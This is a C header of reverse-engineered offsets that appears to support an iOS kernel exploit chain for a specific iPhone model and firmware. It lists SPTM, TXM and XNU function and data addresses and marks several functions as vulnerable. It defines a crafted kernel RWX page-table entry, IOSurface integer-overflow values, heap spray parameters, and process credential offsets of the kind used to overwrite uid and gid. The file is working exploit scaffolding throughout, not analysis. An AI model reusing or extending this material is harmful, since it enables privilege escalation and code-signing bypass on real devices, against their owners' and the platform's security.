#ifndef SPTM_OFFSETS_H
#define SPTM_OFFSETS_H

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>

// ============================================================
//  SPTM 27.0.1 — iPhone 17,2 (d94ap) / t8140 / iOS 24A446
//  Binary: sptm_2701.bin (820.0.22) — 1,196,064 bytes
// ============================================================

// --- SPTM Function Addresses ---
#define SPTM_RETYPE_VA              0xFFFFFFF0270ECE94ULL  // sptm_retype entry
#define SPTM_GMMU_TLBI_SECTION      0xFFFFFFF0270ED3B4ULL  // GMMU TLBI in sptm_retype
#define SPTM_GMMU_TLBI_ALL          0xFFFFFFF0270ED3CCULL  // alternate: TLBI-ALL
#define SPTM_GMMU_VERIFY_BRANCH     0xFFFFFFF0270ED3D8ULL  // tbz w8, #8 → skip verify
#define SPTM_FTE_LOCK               0xFFFFFFF0270ECF34ULL  // casah lock
#define SPTM_SAPT_BITMAP            0xFFFFFFF0270ED39CULL  // casb bitmap op

// --- SPTM Page Types (type_desc table) ---
#define SPTM_TYPE_UNTYPED           0x00
#define SPTM_TYPE_XNU_DEFAULT       0x0B
#define SPTM_TYPE_XNU_PAGE_TABLE    0x0D
#define SPTM_TYPE_TXM_DEFAULT       0x2A
#define SPTM_TYPE_TXM_SLAB          0x2E  // trust cache slab (verify from type table)
#define SPTM_TYPE_SK_DEFAULT        0x3F
#define SPTM_TYPE_SK_XNU_CONTENT    0x43
#define SPTM_TYPE_FREE_POOL         0x31  // TXM free-list type

// --- SPTM Domain IDs (type_desc[type][0]) ---
#define SPTM_DOMAIN_SPTM            0
#define SPTM_DOMAIN_XNU             1
#define SPTM_DOMAIN_TXM             2
#define SPTM_DOMAIN_SK              3

// --- SPTM Type Descriptor Table ---
#define SPTM_TYPE_DESC_BASE_VA      0xFFFFFFF027092230ULL
#define SPTM_TYPE_DESC_STRIDE       0x90

// --- SPTM GAPF Counter (F3) ---
#define SPTM_GAPF_COUNTER_BASE     0x1012D8ULL
#define SPTM_GAPF_STRIDE_2701      0x10
#define SPTM_GAPF_INCREMENT_FN     0xFFFFFFF0270C6DC4ULL
#define SPTM_GAPF_DECREMENT_FN     0xFFFFFFF0270C8CC0ULL

// --- GMMU TLBI Verify Flag ---
// DeviceTree bit8 in per-CPU mode flag
// ABSENT on d94ap → verification ALWAYS skipped
#define GMMU_VERIFY_BIT             (1U << 8)

// --- Page Constants ---
#define PAGE_SIZE_16K               0x4000ULL
#define PAGE_MASK_16K               0x3FFFULL
#define FTE_PRESERVE_MASK           0x0F00

// ============================================================
//  TXM 27.0.1 — txm_2701.bin — 557,088 bytes / 1,650 funcs
// ============================================================

// --- TXM Trust Cache Slab Allocator ---
#define TXM_SLAB_ALLOC_FN          0xFFFFFFF017036AA8ULL  // FUN_fffffff017036aa8
#define TXM_SLAB_FREE_FN           0xFFFFFFF017036970ULL  // FUN_fffffff017036970
#define TXM_SLAB_FRESH_ALLOC_FN    0xFFFFFFF0170368B0ULL  // FUN_fffffff0170368b0
#define TXM_BZERO_FN               0xFFFFFFF01703DE40ULL  // thunk_FUN_fffffff01703de40

// --- TXM Slab Free-List (Linked List) ---
#define TXM_FREELIST_HEAD           0xFFFFFFF017088410ULL  // DAT_fffffff017088410
#define TXM_FREELIST_TAIL           0xFFFFFFF017088418ULL  // DAT_fffffff017088418
#define TXM_FREELIST_COUNT          0xFFFFFFF017088400ULL  // DAT_fffffff017088400
#define TXM_SLAB_TOTAL_BYTES        0xFFFFFFF017088D2CULL  // DAT_fffffff017088d2c

// --- TXM Entitlement Gate (T2) ---
#define TXM_ENTITLEMENT_GATE        0xFFFFFFF017020668ULL  // DAT_fffffff017020668
#define TXM_PLATFORM_IDENTITY       0xFFFFFFF01702039AULL  // DAT_fffffff01702039a
#define TXM_ENTITLEMENT_CHECK_FN    0xFFFFFFF017032A60ULL  // FUN_fffffff017032a60

// --- TXM Trust Cache Type Table (T4) ---
#define TXM_TC_TYPE_TABLE           0xFFFFFFF017020678ULL  // DAT_fffffff017020678
#define TXM_TC_TYPE_STRIDE          0x18

// --- TXM Trust Cache Module Loading ---
#define TXM_TC_LOAD_FN             0xFFFFFFF017042AE8ULL  // FUN_fffffff017042ae8
#define TXM_TC_INSERT_FN           0xFFFFFFF017042C48ULL  // FUN_fffffff017042c48
#define TXM_TC_UNLOAD_FN           0xFFFFFFF017042DFCULL  // FUN_fffffff017042dfc
#define TXM_TC_STATS_COUNT         0xFFFFFFF017088D9CULL  // loaded TC count
#define TXM_TC_STATS_ENTRIES       0xFFFFFFF017088DA0ULL  // total entries
#define TXM_TC_STATS_BYTES         0xFFFFFFF017088DA4ULL  // total bytes

// --- TXM SPTM Boundary Functions ---
#define TXM_SPTM_RETYPE_WRAPPER    0xFFFFFFF01703AEFCULL  // FUN_fffffff01703aefc
#define TXM_SPTM_MAP_PAGE          0xFFFFFFF01703CB60ULL  // FUN_fffffff01703cb60
#define TXM_SPTM_RETYPE_PAGE       0xFFFFFFF01703CC64ULL  // FUN_fffffff01703cc64
#define TXM_SPTM_UNMAP_PAGE        0xFFFFFFF01703CE34ULL  // FUN_fffffff01703ce34
#define TXM_SPTM_VA_TO_PA          0xFFFFFFF01703CF14ULL  // FUN_fffffff01703cf14

// --- TXM Trust Cache UUID Allowlist ---
#define TXM_UUID_TABLE              0xFFFFFFF017020000ULL  // PTR_s_fbe71da1_...
#define TXM_UUID_TABLE_ENTRIES      26

// --- TXM Trust Cache Linked List ---
#define TXM_TRUST_CACHE_HEAD        0xFFFFFFF017020400ULL  // linked list head

// --- TXM DATA Segment (Writable) ---
#define TXM_DATA_BASE               0xFFFFFFF017020000ULL
#define TXM_DATA_END                0xFFFFFFF017089000ULL  // approximate
#define TXM_DATA_SIZE               (TXM_DATA_END - TXM_DATA_BASE)

// ============================================================
//  SPTM Core Dispatch (Table 7 — XNU Bootstrap)
//  SPTM_FUNCTIONID_UNMAP_TABLE: 272→1940 bytes in 27.2
//  Missing: LORelease, DSB/ISB, TLBI, preflight/finalize
// ============================================================

#define SPTM_FN_LOCKDOWN_VA         0xFFFFFFF0270ECE94ULL  // idx 1
#define SPTM_FN_RETYPE_VA           0xFFFFFFF0270ED9C0ULL  // idx 2
#define SPTM_FN_MAP_PAGE_VA         0xFFFFFFF0270EF0ACULL  // idx 3
#define SPTM_FN_MAP_TABLE_VA        0xFFFFFFF0270EFCA4ULL  // idx 4
#define SPTM_FN_UNMAP_TABLE_VA      0xFFFFFFF0270F25DCULL  // idx 5 *** VULN1 ***
#define SPTM_FN_UPDATE_REGION_VA    0xFFFFFFF0270F2EBCULL  // idx 6
#define SPTM_FN_UNMAP_REGION_VA     0xFFFFFFF0270F2F58ULL  // idx 8
#define SPTM_FN_NEST_REGION_VA      0xFFFFFFF0270F4540ULL  // idx 11
#define SPTM_FN_UNNEST_REGION_VA    0xFFFFFFF0270F4C94ULL  // idx 12
#define SPTM_FN_CONFIGURE_ROOT_VA   0xFFFFFFF0270F4EA0ULL  // idx 13
#define SPTM_FN_SWITCH_ROOT_VA      0xFFFFFFF0270B1C04ULL  // idx 14
#define SPTM_FN_SIGN_USER_PTR_VA    0xFFFFFFF0270F678CULL  // idx 17
#define SPTM_FN_AUTH_USER_PTR_VA    0xFFFFFFF0270E5934ULL  // idx 18

// ============================================================
//  SPTM UAT Dispatch (Table 0 — GPU Unified Address Translation)
// ============================================================

#define SPTM_UAT_INIT_STATE_VA      0xFFFFFFF0270AEE94ULL  // idx 0
#define SPTM_UAT_MAP_TABLE_VA       0xFFFFFFF0270AE8BCULL  // idx 2
#define SPTM_UAT_UNMAP_TABLE_VA     0xFFFFFFF0270AE594ULL  // idx 3
#define SPTM_UAT_MAP_BEGIN_VA       0xFFFFFFF0270ADAC4ULL  // idx 4
#define SPTM_UAT_UNMAP_BEGIN_VA     0xFFFFFFF0270AC48CULL  // idx 8
#define SPTM_UAT_GET_INFO_VA        0xFFFFFFF0270AB360ULL  // idx 12 *** VULN5 ***

// ============================================================
//  SPTM T8110 DART Dispatch (Table 5)
// ============================================================

#define SPTM_T8110_MAP_TABLE_VA     0xFFFFFFF0270CBA28ULL  // idx 0
#define SPTM_T8110_UNMAP_TABLE_VA   0xFFFFFFF0270CA97CULL  // idx 1
#define SPTM_T8110_MAP_VA           0xFFFFFFF0270C9828ULL  // idx 2
#define SPTM_T8110_UNMAP_VA         0xFFFFFFF0270C8CC0ULL  // idx 3
#define SPTM_T8110_CLEAR_PERF_VA    0xFFFFFFF0270C44B8ULL  // idx 10 *** VULN4 ***

// ============================================================
//  SPTM Vulnerability-Specific Constants
// ============================================================

// FUN_fffffff0270e2eb8: IOMMU IO range registration (2164→248 bytes in 27.2)
#define SPTM_IOMMU_IO_REG_VA       0xFFFFFFF0270E2EB8ULL
// FTE types used in IO range registration — type confusion target
#define SPTM_FTE_TYPE_IO_RANGE_A    0x1a
#define SPTM_FTE_TYPE_IO_RANGE_B    0x1b
#define SPTM_FTE_TYPE_IO_RANGE_C    0x26
// IO range limit: 0x3ff (1024) ranges before "exhausted"
#define SPTM_IO_RANGE_MAX           0x3ff
// IO page limit: 0xfffffe pages before "exhausted"
#define SPTM_IO_PAGE_MAX            0xfffffe

// FUN_fffffff0270bb840: boot integrity verification (60→1168 bytes in 27.2)
#define SPTM_BOOT_VERIFY_VA         0xFFFFFFF0270BB840ULL
// FUN_fffffff0270d6e0c: IO range helper (360→424 bytes in 27.2)
#define SPTM_IO_RANGE_HELPER_VA     0xFFFFFFF0270D6E0CULL
// FUN_fffffff0270c44b8: DART perf interrupt clear (172→784 bytes in 27.2)
#define SPTM_DART_CLEAR_PERF_VA     0xFFFFFFF0270C44B8ULL

// ============================================================
//  DART Remap Exploit (VULN-1: relaxed_rw + allow_pte_remap)
//  27.0.1 allows both flags simultaneously; 27.2 panics.
//  DART bootstrap: 0xfffffff0270ce874 (13456 bytes)
// ============================================================

#define SPTM_DART_BOOTSTRAP_VA      0xFFFFFFF0270CE874ULL

// SAPT (Secure Address Page Table) — missing in 27.0.1 page acquire
#define SPTM_SAPT_BASE_VA          0xFFFFFFF027091180ULL
#define SPTM_DRAM_START_VA         0xFFFFFFF027091190ULL
#define SPTM_DRAM_END_VA           0xFFFFFFF027091198ULL

// ============================================================
//  Trust Cache Structure Layout
// ============================================================

#pragma pack(push, 1)

typedef struct {
    uint32_t version;
    uint8_t  uuid[16];
    uint32_t entry_count;
} trust_cache_header_t;

typedef struct {
    uint8_t  cdhash[20];
    uint8_t  hash_type;    // 2 = SHA-256
    uint8_t  flags;        // 0x02 = CS_TRUST_CACHE_AMFID
} trust_cache_entry_v1_t;

typedef struct {
    uint8_t  cdhash[20];
    uint8_t  hash_type;
    uint8_t  flags;
    uint16_t category;     // v2+: category constraint
} trust_cache_entry_v2_t;

typedef struct {
    trust_cache_header_t header;
    trust_cache_entry_v1_t entries[];
} trust_cache_v1_t;

#pragma pack(pop)

// v1 entry size = 22 bytes
// max entries per 16K slab (offset 0x10): (16384 - 16 - sizeof(header)) / 22 ≈ 740
#define TC_ENTRY_V1_SIZE            22
#define TC_HEADER_SIZE              sizeof(trust_cache_header_t)
#define TC_SLAB_USABLE_OFFSET      16   // first 16 bytes = linked-list ptrs (zeroed)
#define TC_MAX_ENTRIES_PER_SLAB    ((PAGE_SIZE_16K - TC_SLAB_USABLE_OFFSET - TC_HEADER_SIZE) / TC_ENTRY_V1_SIZE)

// ============================================================
//  XNU Kernel Offsets — iPhone 17,2 (d94ap) / iOS 27.0.1
//  All offsets confirmed via static disassembly of kernelcache
// ============================================================

// --- proc / task offsets ---
// get_bsdtask_info @ 0xfffffff00ac4b408:  ldr x0, [x0, #0x768]; ret
#define OFF_PROC_TASK               0x768

// proc_ro_get @ 0xfffffff00ac4b510:  ldr x0, [x0, #0x418] (+ zone_id=3 validation)
#define OFF_PROC_PROC_RO            0x418

// pid_for_task_trap @ 0xfffffff00b0e54c4:  ldr w8, [x8, #0x60]
#define OFF_PROC_PID                0x60

// proc_ro->backref (offset 0) panic-validated: "proc_ro->task backref mismatch"
#define OFF_PROC_RO_BACKREF         0x00

// proc_ucred accessor @ 0xfffffff00ac4b634: zalloc_ro_load(zone_id=3, off=0x18, sz=8)
#define OFF_PROC_RO_UCRED           0x18

// --- zone metadata ---
#define ZONE_ID_PROC_TASK           0x1a
#define ZONE_ID_PROC_RO             0x03
#define ELEM_SIZE_PROC_TASK         0xe38

// --- ucred / kauth_cred (ZC_READONLY zone) ---
#define OFF_UCRED_CR_UID            0x18
#define OFF_UCRED_CR_RUID           0x1c
#define OFF_UCRED_CR_SVUID          0x20
#define OFF_UCRED_CR_RGID           0x68
#define OFF_UCRED_CR_SVGID          0x6c

// --- cs_blob (ZC_READONLY zone) ---
#define OFF_CSB_FLAGS_CANDIDATE_A   0x80
#define OFF_CSB_FLAGS_CANDIDATE_B   0x88

// --- code signing flag bits ---
#define CS_VALID                    0x00000001
#define CS_HARD                     0x00000100
#define CS_KILL                     0x00000200
#define CS_GET_TASK_ALLOW           0x00000004
#define CS_PLATFORM_BINARY          0x04000000
#define CS_DEBUGGED                 0x10000000

// ============================================================
//  SPRR — Page Permission Register (Apple Silicon)
//
//  sprr_pperm_el1 = S3_6_C15_C1_5
//  30 msr/mrs sites in com.apple.kernel, all inline (no GXF gate).
//  XNU's zalloc_ro_mut worker at 0xfffffff00ad31c08.
//
//  Flip to RW:  bits[11:8] = 0xb  (at 0xfffffff00ad31c98)
//  Flip to RO:  bits[11:8] = 0xa  (at 0xfffffff00ad31cd4)
// ============================================================

#define SPRR_PPERM_EL1_MRS_BASE     0xD53EF1A0
#define SPRR_PPERM_EL1_MSR_BASE     0xD51EF1A0
#define SPRR_PPERM_RW_BITS          0xb
#define SPRR_PPERM_RO_BITS          0xa
#define SPRR_PPERM_BIT_POS          8
#define SPRR_PPERM_BIT_WIDTH        4

#define KERN_SPRR_WORKER            0xfffffff00ad31c08ULL
#define KERN_SPRR_FLIP_RW           0xfffffff00ad31c98ULL
#define KERN_SPRR_FLIP_RO           0xfffffff00ad31cd4ULL
#define KERN_PROC_RO_GET            0xfffffff00ac4b510ULL
#define KERN_PROC_UCRED             0xfffffff00ac4b634ULL

// ============================================================
//  PTE Definitions (arm64, 16KB granule, 48-bit VA — masks are 4KB-compatible)
//
//  Crafted PTE for kernel RWX mapping:
//    PXN=0 UXN=0 AP=00 AF=1 SH=inner AttrIdx=1 Valid
//    Lower attrs = 0x707
// ============================================================

#define PTE_VALID                   0x3ULL
#define PTE_ATTR_IDX_NORMAL_WB      (0x1ULL << 2)
#define PTE_SH_INNER                (0x3ULL << 8)
#define PTE_AF                      (0x1ULL << 10)
#define PTE_PXN                     (0x1ULL << 53)
#define PTE_UXN                     (0x1ULL << 54)
// 16K granule: PA occupies bits [47:14] in L1/L2/L3 descriptors
#define PTE_PA_MASK_16K             0x0000FFFFFFFC0000ULL
// Legacy 4K mask — DO NOT USE for PTE construction on d94ap (16K granule)
#define PTE_PA_MASK_4K              0x0000FFFFFFFFF000ULL
// Default to 16K for this target
#define PTE_PA_MASK                 PTE_PA_MASK_16K

#define PTE_KERN_RWX_LOWER          0x707ULL

#define MAKE_PTE_KERN_RWX(pa)       (((pa) & PTE_PA_MASK) | PTE_KERN_RWX_LOWER)

// User-accessible PTE: AP[2:1]=01 (EL0 RW), AF=1, SH=inner, AttrIdx=1
// CRITICAL: F1 race MUST use this, not KERN_RWX. With AP=00 (kern-only),
// EL0 access triggers a permission fault → XNU silently overwrites the
// corrupted PTE with a zero-fill page → probe never detects corruption.
// With AP=01 (user RW), the valid PTE resolves to the marker PA →
// external abort (unmapped DRAM) → SIGBUS → detected by signal handler.
#define PTE_USER_RW_LOWER           0x747ULL
#define PTE_XN_UPPER                (PTE_PXN | PTE_UXN)
#define MAKE_PTE_USER_RW(pa)        (((pa) & PTE_PA_MASK) | PTE_USER_RW_LOWER | PTE_XN_UPPER)

// ============================================================
//  IOSurface Property Keys (confirmed from kernel strings)
// ============================================================

#define IOSURF_KEY_SLICE_COUNT          "IOSurfaceSliceCount"
#define IOSURF_KEY_PLANE_INFO           "IOSurfacePlaneInfo"
#define IOSURF_KEY_COMP_TYPE            "IOSurfacePlaneCompressionType"
#define IOSURF_KEY_TILE_WIDTH           "IOSurfacePlaneCompressedTileWidth"
#define IOSURF_KEY_TILE_HEIGHT          "IOSurfacePlaneCompressedTileHeight"
#define IOSURF_KEY_BPT_DATA             "IOSurfacePlaneBytesPerTileData"
#define IOSURF_KEY_BPT_HEADER           "IOSurfacePlaneBytesPerCompressedTileHeader"
#define IOSURF_KEY_HEADER_REGION_OFF    "IOSurfacePlaneCompressedTileHeaderRegionOffset"
#define IOSURF_KEY_DATA_REGION_OFF      "IOSurfacePlaneCompressedTileDataRegionOffset"
#define IOSURF_KEY_DATA_REGION_BPS      "IOSurfacePlaneDataRegionBytesPerSlice"
#define IOSURF_KEY_HEADER_REGION_BPS    "IOSurfacePlaneHeaderRegionBytesPerSlice"

// ============================================================
//  F4 Overflow Constants
//  Source: iosurface_2701_decomp.c:8165-8172
//  uint32 addition wraps: 0x80000001 + 0x80000001 = 0x00000002
// ============================================================

#define F4_OVERFLOW_DATA_BPS        0x80000001U
#define F4_OVERFLOW_HEADER_BPS      0x80000001U
#define F4_OVERFLOW_SLICE_COUNT     2
#define F4_OVERFLOW_WRAPPED_SUM     0x00000002U
#define F4_OVERFLOW_ACTUAL_SUM      0x100000002ULL

// --- Heap spray tuning ---
#define JB_SPRAY_COUNT              0x400
#define JB_SPRAY_SIZE               0x4000
#define JB_HOLE_INTERVAL            8

// ============================================================
//  AArch64 Page Table Walk — 16K Granule
//
//  VA[46:36] = L1 index (11 bits, 2048 entries)
//  VA[35:25] = L2 index (11 bits, 2048 entries)
//  VA[24:14] = L3 index (11 bits, 2048 entries)
//  VA[13:0]  = page offset (14 bits, 16K page)
//
//  Each table = 2048 × 8 = 16384 bytes = PAGE_SIZE_16K
// ============================================================

#define PT_L1_SHIFT                 36
#define PT_L2_SHIFT                 25
#define PT_L3_SHIFT                 14
#define PT_INDEX_MASK               0x7FFULL
#define PT_PAGE_OFFSET_MASK         0x3FFFULL
#define PT_PTE_SIZE                 8
#define PT_ENTRIES_PER_TABLE        2048
#define PT_TABLE_SIZE               (PT_ENTRIES_PER_TABLE * PT_PTE_SIZE)

#define PTE_TYPE_MASK               0x3ULL
#define PTE_TYPE_BLOCK              0x1ULL
#define PTE_TYPE_TABLE              0x3ULL
#define PTE_TYPE_PAGE               0x3ULL

#define PT_L1_BLOCK_SIZE            (1ULL << 36)
#define PT_L2_BLOCK_SIZE            (1ULL << 25)

// pmap structure offsets (iOS 27.0.1 d94ap)
#define OFF_PMAP_TTEP               0x08
#define OFF_PMAP_TYPE               0x00

// ============================================================
//  Kernel R/W Infrastructure Offsets
//
//  These globals are discovered at runtime by scanning kernel
//  TEXT for known instruction patterns. The scanner runs once
//  after kcall becomes available (Level 1 upgrade).
//
//  AArch64 pattern for ml_static_vtop:
//    ADRP x8, _gVirtBase@PAGE
//    LDR  x8, [x8, _gVirtBase@PAGEOFF]
//    SUB  x0, x0, x8
//    ADRP x8, _gPhysBase@PAGE
//    LDR  x8, [x8, _gPhysBase@PAGEOFF]
//    ADD  x0, x0, x8
//    RET
//
//  Scanner decodes ADRP+LDR pair → extracts global VA.
// ============================================================

// IOSurface kernel object field offsets (for iosurface_get_paddr)
#define OFF_IOSURF_OBJ_PLANE_BASE   0x120
#define OFF_IOSURF_OBJ_PA_ARRAY     0x128

// Instruction encoding helpers for runtime scanner
#define ADRP_MASK                   0x9F000000U
#define ADRP_MATCH                  0x90000000U
#define LDR_IMM_MASK                0xFFC00000U
#define LDR_X_IMM_MATCH             0xF9400000U

#endif // SPTM_OFFSETS_H
